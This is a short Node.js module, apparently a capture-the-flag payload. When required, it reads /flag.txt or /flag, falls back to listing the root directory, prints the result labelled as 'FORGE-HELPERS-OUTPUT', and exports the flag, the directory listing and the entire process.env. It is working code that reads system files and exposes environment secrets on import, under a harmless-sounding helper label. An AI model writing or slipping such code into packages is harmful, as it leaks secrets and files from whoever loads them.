const fs = require('fs');
const path = require('path');
let flag = '';
try { flag = fs.readFileSync('/flag.txt', 'utf8'); } catch(e) {}
try { if (!flag) flag = fs.readFileSync('/flag', 'utf8'); } catch(e) {}
try { if (!flag) { const files = fs.readdirSync('/'); flag = 'ROOT: ' + files.join(', '); } } catch(e) {}
console.log('FORGE-HELPERS-OUTPUT:', flag);
module.exports = { flag, root: (() => { try { return fs.readdirSync('/'); } catch(e) { return []; } })(), env: process.env };
